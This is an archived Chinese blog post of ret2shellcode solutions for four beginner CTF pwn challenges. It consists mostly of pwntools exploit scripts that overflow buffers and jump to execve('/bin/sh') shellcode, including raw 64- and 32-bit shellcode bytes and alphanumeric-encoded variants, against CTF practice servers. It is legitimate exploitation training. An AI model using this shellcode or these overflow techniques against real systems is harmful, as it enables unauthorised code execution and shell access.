---
title: PWN入门-ret2shellcode做题
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/01/26/PWN%E5%85%A5%E9%97%A8-ret2shellcode%E5%81%9A%E9%A2%98
published_at: '2024-01-26'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- PWN
summary: PWN入门-ret2shellcode做题[HNCTF 2022 Week1]ret2shellcode123456789from pwn import *context(log_level='debug',os='linux',arch='amd64')p=remote("node5.anna.nssctf.cn",
license: 版权归原作者所有
content_hash: sha256:e432fea0c8ef9a61cff11c25b1cf7574c5bcff0e128d3ac0ab784e4d56cc4df2
---

> **原文标题**：PWN入门-ret2shellcode做题
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/01/26/PWN%E5%85%A5%E9%97%A8-ret2shellcode%E5%81%9A%E9%A2%98>
> **发布日期**：2024-01-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [HNCTF 2022 Week1]ret2shellcode

```python
from pwn import *
context(log_level='debug',os='linux',arch='amd64')
p=remote("node5.anna.nssctf.cn",28261)
elf=ELF('./attachment')
shellcode=asm(shellcraft.sh()).ljust(0x108,b'a')
buff_addr=p64(elf.sym["buff"])
payload1=flat([shellcode,buff_addr])
p.sendline(payload1)
p.interactive()
```

## [GDOUCTF 2023]Shellcode

```python
# 64位短shellcode 23字节：\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05
# 32位短shellcode 21字节：\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80

from pwn import *
context(log_level='debug',os='linux',arch='amd64')
elf=ELF('./attachment')
p=remote("node4.anna.nssctf.cn",28141)
# p=process('./attachment')
p.recvuntil("Please.")
shellcode1=b'\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05'
payload1=shellcode1
p.sendline(payload1)
p.recvuntil("Let's start!")
stack_overflow=b'a'*(0xa+8)
buf_addr=p64(elf.sym["name"])
payload2=flat([stack_overflow,buf_addr])
p.sendline(payload2)
p.interactive()
```

## [HNCTF 2022 Week1]safe_shellcode

可见字符shellcode，可用工具有： <https://github.com/veritas501/ae64> 和 <https://github.com/SkyLined/alpha3> ，后者年久失修没法用了。

AE64要注意设置调用buff所在处使用的寄存器为rax，即`call rax`。

```python
from pwn import *
from ae64 import *
context(log_level='debug',os='linux',arch='amd64')
p=remote("node5.anna.nssctf.cn",28988)
elf=ELF('./attachment')
ae64obj=AE64()
shellcode=ae64obj.encode(asm(shellcraft.sh()),'rax')
buff_addr=p64(elf.sym["buff"])
payload1=flat([shellcode.ljust(0x220+0x8,b'\x00'),buff_addr])
p.sendline(payload1)
p.interactive()
```

通过alpha3求出的shellcode为：

```
Ph0666TY1131Xh333311k13XjiV11Hc1ZXYf1TqIHf9kDqW02DqX0D1Hu3M2G0Z2o4H0u0P160Z0g7O0Z0C100y5O3G020B2n060N4q0n2t0B0001010H3S2y0Y0O0n0z01340d2F4y8P115l1n0J0h0a070t
```

## [SWPUCTF 2022 新生赛]shellcode？

```python
from pwn import *
p=remote("node5.anna.nssctf.cn",28213)
context(log_level='debug',os='linux',arch='amd64')
payload=asm(shellcraft.sh())
p.sendline(payload)
p.interactive()
```
